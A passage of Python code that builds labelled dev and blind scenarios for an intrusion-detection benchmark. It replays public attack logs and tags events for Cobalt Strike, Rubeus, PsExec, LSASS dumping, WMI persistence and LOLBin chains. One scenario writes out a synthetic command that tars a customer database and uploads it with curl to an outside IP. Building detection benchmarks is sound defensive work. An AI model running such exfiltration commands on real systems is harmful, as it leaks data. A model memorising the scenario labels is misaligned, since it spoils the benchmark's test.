        BENCH_DEV_DIR / "dev-09-covenant-winrm-wmi-persist",
        "dev-09-covenant-winrm-wmi-persist",
        "dev",
        "OTRF Covenant native multi-host Sysmon/Security (PSRemoting WinRM + remote WMI EventSubscription + ntdsutil IFM NTDS.dit)",
    )
    base_ts = 1717500000.0
    hmap = {
        "HR001.shire.com": "HR001.shire.com",
        "HFDC01.shire.com": "DC01.shire.com",
        "IT001.shire.com": "IT001.shire.com",
        "ACCT001.shire.com": "ACCT001.shire.com",
        "WORKSTATION5.theshire.local": "IT001.shire.com",
        "WORKSTATION6.theshire.local": "HR001.shire.com",
        "MORDORDC.theshire.local": "DC01.shire.com",
        "DC01.pandalab.com": "DC01.shire.com",
    }

    def tag_winrm(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "powershell.exe" in img and "memorystream" in cmd:
            return ("winrm_grunt", ["TA0008", "TA0002"])
        return None

    def tag_wmi_sub(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        if eid in ("1", "4688") and "movewmi.exe" in img:
            return ("wmi_remote_sub", ["TA0008", "TA0003"])
        if eid in ("19", "20", "21"):
            return ("wmi_remote_sub", ["TA0003"])
        if eid in ("1", "4688") and "scrcons.exe" in img:
            return ("wmi_remote_sub", ["TA0003", "TA0002"])
        return None

    def tag_ntds(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "ntdsutil.exe" in img and "ifm" in cmd:
            return ("ntdsutil_ifm", ["TA0006"])
        return None

    emit_otrf_archive(w, "covenant_psremoting_grunt.zip", tag_fn=tag_winrm, host_map=hmap, target_base_ts=base_ts, max_bg_per_stream=4000)
    emit_otrf_archive(w, "covenant_wmi_remote_event_subscription_ActiveScriptEventConsumers.zip", tag_fn=tag_wmi_sub, host_map=hmap, target_base_ts=base_ts + 480, max_bg_per_stream=4000)
    emit_otrf_archive(w, "cmd_dumping_ntds_dit_file_ntdsutil.zip", tag_fn=tag_ntds, host_map=hmap, target_base_ts=base_ts + 1020, max_bg_per_stream=8000)
    return w.finalize()


def build_dev_10_dapt_rubeus_psexec(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-10-dapt-recon-rubeus-psexec",
        "dev-10-dapt-recon-rubeus-psexec",
        "dev",
        "DAPT 2020 native Zeek recon & port-4444 backdoor + OTRF native Rubeus asktgt/ptt & Empire PsExec Sysmon/Security",
    )
    base_ts = 1718500000.0
    hmap = {
        "WORKSTATION5": "WORKSTATION5.theshire.local",
        "WORKSTATION6": "WORKSTATION6.theshire.local",
        "MORDORDC": "MORDORDC.theshire.local",
    }

    w.add_bulk("data/SENSOR-DAPT/conn.json", pool.zeek_benign_slice("dapt2020-public-thursday", 9000, target_base_ts=base_ts))
    d_thu = EXTERNAL_SCENARIOS / "dapt2020-public-thursday"
    idx_thu = json.loads((d_thu / "Label_Index.json").read_text(encoding="utf-8"))
    lbl_thu = json.loads((d_thu / "Label.json").read_text(encoding="utf-8"))
    conn_lines = (d_thu / "data" / "network" / "conn.json").read_text(encoding="utf-8").splitlines()
    s1_pids = lbl_thu["storyline_attack_steps"]["S1"][:8]
    s2_pids = lbl_thu["storyline_attack_steps"]["S2"][:6]
    for i, pid in enumerate(s1_pids):
        obj = json.loads(conn_lines[idx_thu[pid]["linenumber"] - 1])
        norm = normalize_zeek_conn_dict(obj, ts_offset=base_ts - 1563459727.0 + i * 2, uid_seed=f"dapt-s1-{i}")
        w.add(
            "data/SENSOR-DAPT/conn.json",
            json.dumps(norm, ensure_ascii=False, separators=(",", ":")),
            step="net_scan",
            tactics=["TA0043", "TA0007"],
            zeek_raw=norm,
        )
    for i, pid in enumerate(s2_pids):
        obj = json.loads(conn_lines[idx_thu[pid]["linenumber"] - 1])
        norm = normalize_zeek_conn_dict(obj, ts_offset=base_ts + 400 - 1563480314.0 + i * 5, uid_seed=f"dapt-s2-{i}")
        w.add(
            "data/SENSOR-DAPT/conn.json",
            json.dumps(norm, ensure_ascii=False, separators=(",", ":")),
            step="backdoor_4444",
            tactics=["TA0011"],
            zeek_raw=norm,
        )

    def tag_rubeus(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "rubeus.exe" in img and "asktgt" in cmd:
            return ("rubeus_ptt", ["TA0006"])
        return None

    def tag_psexec(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        cmd = str(obj.get("CommandLine") or "").lower()
        tgt = str(obj.get("ServiceFileName") or "").lower()
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        if eid == "4697" and "powershell" in tgt and "-enc" in tgt:
            return ("psexec_svc", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and ("powershell" in cmd and "-enc" in cmd and ("cmd.exe" in img or "powershell.exe" in img)):
            return ("psexec_svc", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "whoami.exe" in img:
            return ("post_recon", ["TA0007"])
        return None

    emit_otrf_archive(w, "empire_shell_rubeus_asktgt_ptt.zip", tag_fn=tag_rubeus, host_map=hmap, target_base_ts=base_ts + 700, max_bg_per_stream=1500)
    emit_otrf_archive(w, "empire_psexec_dcerpc_tcp_svcctl.zip", tag_fn=tag_psexec, host_map=hmap, target_base_ts=base_ts + 1100, max_bg_per_stream=3500)
    return w.finalize()


def build_dev_11_benign_win_apt(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-11-benign-win-apt-ops",
        "dev-11-benign-win-apt-ops",
        "dev",
        "PURE BENIGN: Windows-APT 2025 V4 native clean Sysmon/Security slice",
    )
    base_ts = 1719000000.0
    sm, sc = pool.winapt_benign_xml(host_name="CORP-WKS-11.acme.local", target_base_ts=base_ts)
    w.add_bulk("data/CORP-WKS-11.acme.local/windows_event_sysmon.xml", sm)
    w.add_bulk("data/CORP-WKS-11.acme.local/windows_event_security.xml", sc)
    return w.finalize()


def build_dev_12_benign_vagrant_edge(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-12-benign-vagrant-edge-fp-trap",
        "dev-12-benign-vagrant-edge-fp-trap",
        "dev",
        "PURE BENIGN FP TRAP: CyberClear native Windows VMs (benign Vagrant encoded PS, EdgeUpdate Sysmon:8, sysmon->lsass)",
    )
    base_ts = 1719500000.0
    sm1, sc1 = pool.cyberclear_win_xml("cyberclear-sample-018", host_name="DEV-WIN-18.acme.local", target_base_ts=base_ts, keep_fp_traps=True)
    sm2, sc2 = pool.cyberclear_win_xml("cyberclear-sample-020", host_name="DEV-WIN-20.acme.local", target_base_ts=base_ts + 300, keep_fp_traps=True)
    w.add_bulk("data/DEV-WIN-18.acme.local/windows_event_sysmon.xml", sm1)
    w.add_bulk("data/DEV-WIN-18.acme.local/windows_event_security.xml", sc1)
    w.add_bulk("data/DEV-WIN-20.acme.local/windows_event_sysmon.xml", sm2)
    w.add_bulk("data/DEV-WIN-20.acme.local/windows_event_security.xml", sc2)
    return w.finalize()


def build_dev_13_benign_it_change(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-13-benign-it-admin-change",
        "dev-13-benign-it-admin-change",
        "dev",
        "PURE BENIGN IT OPS: MITRE UTICA+NEWYORK clean domain + legitimate MSI/4698 backup/signed PS/Linux admin + cleaned DAPT Zeek",
    )
    base_ts = 1720000000.0
    it_hmap = {
        "UTICA.dmevals.local": "DC-IT-01.corp.local",
        "NEWYORK.dmevals.local": "ADM-WKS-01.corp.local",
        "SCRANTON.dmevals.local": "WKS-IT-02.corp.local",
        "NASHUA.dmevals.local": "WKS-IT-03.corp.local",
    }
    sm_u, sc_u = pool.apt29_clean_host(
        "UTICA", limit=11000, target_base_ts=base_ts, host_override="DC-IT-01.corp.local", host_map=it_hmap
    )
    sm_n, sc_n = pool.apt29_clean_host(
        "NEWYORK", limit=14000, target_base_ts=base_ts, host_override="ADM-WKS-01.corp.local", host_map=it_hmap
    )
    w.add_bulk("data/DC-IT-01.corp.local/windows_event_sysmon.xml", sm_u)
    w.add_bulk("data/DC-IT-01.corp.local/windows_event_security.xml", sc_u)
    w.add_bulk("data/ADM-WKS-01.corp.local/windows_event_sysmon.xml", sm_n)
    w.add_bulk("data/ADM-WKS-01.corp.local/windows_event_security.xml", sc_n)

    w.add(
        "data/ADM-WKS-01.corp.local/windows_event_sysmon.xml",
        make_xml_event(
            channel="Microsoft-Windows-Sysmon/Operational",
            provider="Microsoft-Windows-Sysmon",
            event_id=1,
            ts=base_ts + 410,
            computer="ADM-WKS-01.corp.local",
            record_id=99001,
            fields={
                "Image": "C:\\Windows\\System32\\msiexec.exe",
                "CommandLine": 'msiexec.exe /i "C:\\ProgramData\\CorpIT\\Packages\\7z2408-x64.msi" /qn /norestart',
                "ParentImage": "C:\\Windows\\CCM\\CcmExec.exe",
                "User": "NT AUTHORITY\\SYSTEM",
                "ProcessId": "6144",
                "ParentProcessId": "2412",
            },
        ),
    )
    w.add(
        "data/ADM-WKS-01.corp.local/windows_event_sysmon.xml",
        make_xml_event(
            channel="Microsoft-Windows-Sysmon/Operational",
            provider="Microsoft-Windows-Sysmon",
            event_id=1,
            ts=base_ts + 460,
            computer="ADM-WKS-01.corp.local",
            record_id=99002,
            fields={
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": 'powershell.exe -NoProfile -ExecutionPolicy AllSigned -File "C:\\Program Files\\CorpIT\\Scripts\\Collect-PatchStatus.ps1"',
                "ParentImage": "C:\\Windows\\CCM\\CcmExec.exe",
                "User": "CORP\\svc_sccm",
                "ProcessId": "6218",
                "ParentProcessId": "2412",
            },
        ),
    )
    w.add(
        "data/ADM-WKS-01.corp.local/windows_event_security.xml",
        make_xml_event(
            channel="Security",
            provider="Microsoft-Windows-Security-Auditing",
            event_id=4698,
            ts=base_ts + 500,
            computer="ADM-WKS-01.corp.local",
            record_id=99003,
            fields={
                "SubjectUserName": "svc_backup",
                "SubjectDomainName": "CORP",
                "TaskName": "\\Microsoft\\Windows\\CorpBackup\\NightlySqlVerify",
                "TaskContent": '<Exec><Command>C:\\Program Files\\CorpBackup\\verify.exe</Command><Arguments>--check-only</Arguments></Exec>',
            },
        ),
    )
    syslogs, web_bg = load_cyberclear_linux_bg(base_ts)
    w.add_bulk("data/APP-LNX-IT.corp.local/syslog.log", syslogs)
    w.add_bulk("data/APP-LNX-IT.corp.local/web_access.log", web_bg)
    for i, cmd in enumerate(
        (
            "sudo apt-get update -qq",
            "systemctl status nginx postgresql",
            "df -h /var/log",
            "journalctl -u nginx --since '1 hour ago' -n 30",
            "curl -s http://127.0.0.1:8080/healthz",
        )
    ):
        w.add_bash_entry("data/APP-LNX-IT.corp.local/bash_history/ops.bash_history", base_ts + 200 + i * 45, cmd)
    w.add_bulk(
        "data/SENSOR-IT/conn.json",
        pool.zeek_benign_slice("dapt2020-public-wednesday", 8500, target_base_ts=base_ts, max_orig_bytes=500_000),
    )
    return w.finalize()


def build_dev_14_benign_exchange(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-14-benign-exchange-enterprise",
        "dev-14-benign-exchange-enterprise",
        "dev",
        "PURE BENIGN EXCHANGE: MXS01 native pre-attack Exchange monitoring (MonitorKnowledgeDiscovery.vbs, netsh, HealthMailbox)",
    )

    def drop_after_pre(obj: dict[str, Any]) -> bool:
        ts_s = str(obj.get("TimeCreated") or obj.get("@timestamp") or "")
        return ts_s >= "2021-03-14T01:40:05"

    emit_otrf_archive(
        w,
        "proxylogon_ssrf_rce_poc.zip",
        tag_fn=lambda _: None,
        drop_fn=drop_after_pre,
        max_bg_per_stream=10000,
    )
    return w.finalize()


def build_blind_01_msf_dumpert(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_BLIND_DIR / "blind-01-msf-dumpert-direct-syscall",
        "blind-01-msf-dumpert-direct-syscall",
        "blind",
        "OTRF LSASS Campaign 06 native Sysmon/Security + native Zeek (MKT01 Metasploit + Outflank-Dumpert direct-syscall LSASS dump)",
    )

    def drop_fn(obj: dict[str, Any]) -> bool:
        ts_s = str(obj.get("TimeCreated") or obj.get("@timestamp") or "")
        return ts_s >= "2023-09-05T10:50:20"

    def tag_fn(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or obj.get("SourceImage") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        tgt = str(obj.get("TargetImage") or obj.get("TargetFilename") or "").lower()
        ga = str(obj.get("GrantedAccess") or "").lower()
        if eid in ("1", "4688") and "winx64_payload.exe" in img:
            return ("payload_exec", ["TA0002"])
        if eid in ("1", "4688") and "winx64_payload.exe" in pimg and "cmd.exe" in img:
            return ("payload_exec", ["TA0002"])
        if eid in ("1", "4688") and ("systeminfo" in img or "whoami" in img):
            return ("host_recon", ["TA0007"])
        if eid in ("1", "4688") and "outflank-dumpert.exe" in img:
            return ("dumpert_lsass", ["TA0006", "TA0005"])
        if eid == "11" and "dumpert.dmp" in tgt:
            return ("dumpert_lsass", ["TA0006"])
        if eid == "10" and "outflank-dumpert.exe" in img and "lsass.exe" in tgt and ga in ("0x1fffff", "0x1410", "0x1010", "0x143a"):
            return ("dumpert_lsass", ["TA0006"])
        if eid == "3" and "winx64_payload.exe" in img and str(obj.get("DestinationIp") or "") == "10.0.5.14":
            return ("c2_tls", ["TA0011"])
        return None

    emit_otrf_archive(
        w,
        "metasploit_outflank-dumpert_lsass_memory_dump.zip",
        tag_fn=tag_fn,
        drop_fn=drop_fn,
        max_bg_per_stream=38000,
    )

    def zeek_blind01_rule(zfile: str, raw: dict[str, Any]) -> tuple[str, list[str]] | None:
        if zfile not in ("conn.json", "http.json", "ssl.json"):
            return None
        oh = str(raw.get("id.orig_h") or "")
        rh = str(raw.get("id.resp_h") or "")
        rp = str(raw.get("id.resp_p") or "")
        if "10.0.5.14" in {oh, rh}:
            if rp == "6666" or zfile == "ssl.json":
                return ("c2_tls", ["TA0011"])
            return ("payload_exec", ["TA0011"])
        return None

    w.add_zeek_rule(zeek_blind01_rule)
    zstreams = load_otrf_zeek_zip("metasploit_outflank-dumpert_lsass_memory_dump_zeek_logs.zip", ts_offset=-68400.0)
    for fname, items in zstreams.items():
        for it in items:
            w.add(
                f"data/SENSOR-MKT/{fname}",
                json.dumps(it, ensure_ascii=False, separators=(",", ":")),
                zeek_raw=it,
            )
    return w.finalize()


def build_blind_02_purplesharp_eventlog(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_BLIND_DIR / "blind-02-purplesharp-ad-winrm",
        "blind-02-purplesharp-ad-winrm",
        "blind",
        "OTRF PurpleSharp AD Playbook I native 4-host Sysmon/Security (Kerberoasting 4769 + spray 4625 + WinRM spread) + EventLog Start=4 impairment",
    )
    base_ts = 1721000000.0
    hmap = {
        "WORKSTATION5.theshire.local": "WKS-OPS-05.north.local",
        "WORKSTATION6.theshire.local": "WKS-OPS-06.north.local",
        "WORKSTATION7.theshire.local": "WKS-OPS-07.north.local",
        "MORDORDC.theshire.local": "DC-NORTH-01.north.local",
        "Pedro01": "WKS-OPS-05.north.local",
    }

    def tag_psharp(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        enc = str(obj.get("TicketEncryptionType") or "").lower()
        svc = str(obj.get("ServiceName") or "").lower()
        if eid in ("1", "4688") and ("purplesharp.exe" in img or "netdiagsvc.exe" in img):
            return ("playbook_exec", ["TA0002"])
        if eid == "4625" and str(obj.get("TargetUserName") or "").lower() in ("lrodriguez", "pgustavo", "sysmonsvc", "nxlogsvc", "defensesvc"):
            return ("pass_spray", ["TA0006"])
        if eid == "4769" and enc == "0x17" and svc in ("sysmonsvc", "nxlogsvc", "defensesvc", "otrsvc", "mordorsvc", "svc_audit"):
            return ("kerberoast_4769", ["TA0006"])
        if eid in ("1", "4688") and "wsmprovhost.exe" in pimg and "powershell.exe" in img:
            return ("winrm_spread", ["TA0008", "TA0002"])
        return None

    def tag_evlog(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        tgt = str(obj.get("TargetObject") or "").lower()
        det = str(obj.get("Details") or "").lower()
        if eid in ("1", "4688") and "payload.exe" in img:
            return ("playbook_exec", ["TA0002"])
        if eid == "13" and "\\services\\eventlog\\start" in tgt and "0x00000004" in det:
            return ("eventlog_disable", ["TA0112"])
        return None

    emit_otrf_archive(w, "purplesharp_ad_playbook_I.zip", tag_fn=tag_psharp, host_map=hmap, target_base_ts=base_ts, max_bg_per_stream=10000)
    emit_otrf_archive(w, "reg_disable_eventlog_service_startuptype_modification_via_registry.zip", tag_fn=tag_evlog, host_map=hmap, target_base_ts=base_ts + 480, max_bg_per_stream=4000)
    return w.finalize()


def build_blind_03_cobaltstrike_dcom(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_BLIND_DIR / "blind-03-cobaltstrike-dcom-namedpipe",
        "blind-03-cobaltstrike-dcom-namedpipe",
        "blind",
        "OTRF Cobalt Strike native Sysmon/Security (named-pipe service + pipe cleanup + HTTP Cookie beacon) + Empire DCOM ShellWindows lateral",
    )
    base_ts = 1722000000.0
    hmap = {
        "WORKSTATION5": "FIN-WKS-05.west.local",
        "WORKSTATION5.theshire.local": "FIN-WKS-05.west.local",
        "WORKSTATION6": "FIN-WKS-06.west.local",
        "WORKSTATION6.theshire.local": "FIN-WKS-06.west.local",
        "MORDORDC.theshire.local": "DC-WEST-01.west.local",
    }

    def drop_cs_setup(obj: dict[str, Any]) -> bool:
        blob = (
            str(obj.get("Image") or "")
            + " "
            + str(obj.get("CommandLine") or "")
            + " "
            + str(obj.get("ImageLoaded") or "")
        ).lower()
        return "7z.exe" in blob or "7z.dll" in blob

    def tag_cs(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        tgt = str(
            obj.get("ServiceFileName")
            or obj.get("RelativeTargetName")
            or obj.get("TargetFilename")
            or obj.get("PipeName")
            or ""
        ).lower()
        if eid in ("1", "4688") and "createnamedpipe.exe" in img:
            return ("cs_namedpipe", ["TA0005", "TA0002"])
        if eid == "17" and any(p in tgt for p in ("msse-1337-server", "msagent_fedac123", "postex_ssh_fedac123", "\\334485")):
            return ("cs_namedpipe", ["TA0005", "TA0002"])
        if eid in ("1", "4688") and "taskkill" in img and "createnamedpipe.exe" in cmd:
            return ("cs_pipe_cleanup", ["TA0005"])
        if eid == "11" and "b6a1458f396.exe" in tgt and "prefetch" not in tgt:
            return ("cs_pipe_svc", ["TA0008", "TA0002"])
        if eid == "18" and "\\334485" in tgt:
            return ("cs_pipe_svc", ["TA0003", "TA0002"])
        if eid in ("1", "4688") and ("sc.exe" in img or "cmd.exe" in img) and ("tbbd05" in cmd or "\\\\.\\pipe\\334485" in cmd):
            return ("cs_pipe_svc", ["TA0003", "TA0002"])
        if eid == "4697" and "b6a1458f396" in tgt:
            return ("cs_pipe_svc", ["TA0003", "TA0002"])
        if eid == "5145" and "b6a1458f396.exe" in tgt:
            return ("cs_pipe_svc", ["TA0008"])
        if eid in ("1", "4688") and "b6a1458f396.exe" in img:
            return ("cs_pipe_svc", ["TA0002"])
        if eid in ("1", "4688") and "curl.exe" in img and "cookie:" in cmd:
            return ("cs_cookie_c2", ["TA0011"])
        return None

    def tag_dcom(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "explorer.exe" in pimg and "cmd.exe" in img and "powershell" in cmd and "-enc" in cmd:
            return ("dcom_shellwindows", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and ("cmd.exe" in img or "powershell.exe" in img) and "-enc" in cmd and "sqbgacg" in cmd:
            return ("dcom_shellwindows", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "whoami.exe" in img and "powershell.exe" in pimg:
            return ("dcom_shellwindows", ["TA0007"])
        return None

    emit_otrf_archive(w, "aptsimulator_cobaltstrike.zip", tag_fn=tag_cs, drop_fn=drop_cs_setup, host_map=hmap, target_base_ts=base_ts, max_bg_per_stream=2500)
    emit_otrf_archive(w, "empire_dcom_shellwindows_stager.zip", tag_fn=tag_dcom, host_map=hmap, target_base_ts=base_ts + 420, max_bg_per_stream=14000)
    return w.finalize()


def build_blind_04_linux_exfil_impact(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_BLIND_DIR / "blind-04-linux-exfil-impact-combo",
        "blind-04-linux-exfil-impact-combo",
        "blind",
        "UWF-ZeekData22 native TA0043 recon + CyberClear sample-012 Linux proxy wget + cron persistence + archive exfiltration",
    )
    base_ts = 1765385000.0
    host = "app-edge-04.prod.local"

    w.add_bulk("data/SENSOR-PROD/conn.json", pool.zeek_benign_slice("uwf-zeekdata22-0af89d10", 14000, target_base_ts=base_ts))
    d_uwf = EXTERNAL_SCENARIOS / "uwf-zeekdata22-0af89d10"
    idx_uwf = json.loads((d_uwf / "Label_Index.json").read_text(encoding="utf-8"))
    lbl_uwf = json.loads((d_uwf / "Label.json").read_text(encoding="utf-8"))
    uwf_lines = (d_uwf / "data" / "network" / "conn.json").read_text(encoding="utf-8").splitlines()
    for i, pid in enumerate(lbl_uwf["ta_physical_ids"]["TA0043"][:10]):
        obj = json.loads(uwf_lines[idx_uwf[pid]["linenumber"] - 1])
        first_ts = parse_ts_any(obj.get("ts")) or 1640000000.0
        norm = normalize_zeek_conn_dict(obj, ts_offset=base_ts - first_ts + i * 1.5, uid_seed=f"uwf-recon-{i}")
        w.add(
            "data/SENSOR-PROD/conn.json",
            json.dumps(norm, ensure_ascii=False, separators=(",", ":")),
            step="uwf_recon",
            tactics=["TA0043"],
            zeek_raw=norm,
        )

    syslogs, web_bg = load_cyberclear_linux_bg(base_ts)
    w.add_bulk(f"data/{host}/syslog.log", syslogs)
    w.add_bulk(f"data/{host}/web_access.log", web_bg)
    w.add_bulk(f"data/{host}/ecar.json", make_linux_bg_ecar(host, base_ts, count=180))

    s12_auth = (EXTERNAL_SCENARIOS / "cyberclear-sample-012" / "data" / "client" / "auth.log").read_text(
        encoding="utf-8", errors="replace"
    ).splitlines()
    for line in s12_auth:
        if "wget" in line.lower() and "rustdesk" in line.lower():
            w.add(f"data/{host}/syslog.log", line.strip(), step="proxy_download", tactics=["TA0011"])

    _add_linux_proc_pair(
        w,
        f"data/{host}/ecar.json",
        ts=base_ts + 610,
        host=host,
        user="root",
        pid=2772,
        ppid=542,
        image="/bin/sh",
        cmd="/bin/sh -c /opt/cache/sync_agent.sh",
        parent_image="/usr/sbin/cron",
        step="cron_persist",
        tactics=["TA0003", "TA0002"],
    )
    w.add_bash_entry(
        f"data/{host}/bash_history/root.bash_history",
        base_ts + 920,
        "tar czf /tmp/.db_dump.tgz /var/backups/customer_db && curl -sS -F 'file=@/tmp/.db_dump.tgz' http://198.51.100.77:8443/upload",
        step="archive_exfil",
        tactics=["TA0009", "TA0010"],
    )
    _add_linux_proc_pair(
        w,
        f"data/{host}/ecar.json",
        ts=base_ts + 920.5,
        host=host,
        user="root",
        pid=3103,
        ppid=2772,
        image="/bin/tar",
        cmd="tar czf /tmp/.db_dump.tgz /var/backups/customer_db",
        parent_image="/bin/sh",
        step="archive_exfil",
        tactics=["TA0009"],
    )
    _add_linux_proc_pair(
        w,
        f"data/{host}/ecar.json",
        ts=base_ts + 922,
        host=host,
        user="root",
        pid=3104,
        ppid=2772,
        image="/usr/bin/curl",
        cmd="curl -sS -F file=@/tmp/.db_dump.tgz http://198.51.100.77:8443/upload",
        parent_image="/bin/sh",
        step="archive_exfil",
        tactics=["TA0010"],
        flow_dst=("198.51.100.77", 8443),
    )
    return w.finalize()


def build_blind_05_lolbin_stealth(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_BLIND_DIR / "blind-05-stealth-evasion-lolbin-chain",
        "blind-05-stealth-evasion-lolbin-chain",
        "blind",
        "OTRF native LOLBin & defense-impairment chain: wmic remote XSL + mshta GetObject SCT + Fax service hijack + netsh firewall tamper",
    )
    base_ts = 1723000000.0
    hmap = {
        "WORKSTATION5": "ENG-LAP-09.corp.local",
        "WORKSTATION5.mordor.local": "ENG-LAP-09.corp.local",
        "WORKSTATION5.theshire.local": "ENG-LAP-09.corp.local",
    }

    def tag_wmic(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "wmic.exe" in img and "/format:" in cmd:
            return ("wmic_xsl", ["TA0005", "TA0002"])
        if eid in ("1", "4688") and img.endswith("\\calc.exe"):
            return ("wmic_xsl", ["TA0002"])
        return None

    def tag_mshta(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "mshta.exe" in img and "getobject" in cmd:
            return ("mshta_sct", ["TA0005", "TA0002"])
        if eid in ("1", "4688") and img.endswith("\\calc.exe"):
            return ("mshta_sct", ["TA0002"])
        return None

    def tag_fax_svc(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        tgt = str(obj.get("TargetObject") or "").lower()
        if eid in ("1", "4688") and "sc.exe" in img and "fax" in cmd:
            return ("fax_svc_persist", ["TA0003", "TA0004"])
        if eid == "13" and "\\services\\fax\\imagepath" in tgt:
            return ("fax_svc_persist", ["TA0003"])
        if eid in ("1", "4688") and "powershell.exe" in img and ("services.exe" in pimg or "t1543.003" in cmd or "svchealthcheck" in cmd):
            return ("fax_svc_persist", ["TA0002", "TA0003"])
        return None

    def tag_netsh_fw(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        tgt = str(obj.get("TargetObject") or obj.get("FilterName") or "").lower()
        det = str(obj.get("Details") or "").lower()
        if eid in ("1", "4688") and "netsh.exe" in img and "advfirewall" in cmd:
            return ("netsh_fw_impair", ["TA0112"])
        if eid == "13" and "firewallpolicy\\firewallrules" in tgt and ("atomic testing" in det or "winrm-health" in det or "450" in det):
            return ("netsh_fw_impair", ["TA0112"])
        if eid == "5447" and ("atomic testing" in tgt or "winrm-health" in tgt):
            return ("netsh_fw_impair", ["TA0112"])
        return None

    emit_otrf_archive(w, "wmic_remote_xsl_jscript.zip", tag_fn=tag_wmic, drop_fn=_is_lab_setup_1102, host_map=hmap, target_base_ts=base_ts, max_bg_per_stream=2000)
    emit_otrf_archive(w, "cmd_mshta_javascript_getobject_sct.zip", tag_fn=tag_mshta, drop_fn=_is_lab_setup_1102, host_map=hmap, target_base_ts=base_ts + 300, max_bg_per_stream=2000)
    emit_otrf_archive(w, "cmd_service_mod_fax.zip", tag_fn=tag_fax_svc, drop_fn=_is_lab_setup_1102, host_map=hmap, target_base_ts=base_ts + 660, max_bg_per_stream=2000)
    emit_otrf_archive(w, "cmd_netsh_fw_mod_open_ports.zip", tag_fn=tag_netsh_fw, drop_fn=_is_lab_setup_1102, host_map=hmap, target_base_ts=base_ts + 960, max_bg_per_stream=2000)
    return w.finalize()


def build_blind_06_benign_pandalab(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_BLIND_DIR / "blind-06-benign-pandalab-workstation",
        "blind-06-benign-pandalab-workstation",
        "blind",
        "PURE BENIGN WORKSTATION: Pre-attack PRD01 + MKT01 native Sysmon/Security + OTRF native benign Zeek",
    )
    base_ts = 1724000000.0

    emit_otrf_archive(
        w,
        "metasploit_comsvcs_lsass_memory_dump.zip",
        tag_fn=lambda _: None,
        drop_fn=lambda o: str(o.get("TimeCreated") or o.get("@timestamp") or "") >= "2023-08-18T08:56:40",
        host_map={"PRD01.pandalab.com": "OPS-DESK-01.panda.local"},
        target_base_ts=base_ts,
        max_bg_per_stream=18000,
    )
    emit_otrf_archive(
        w,
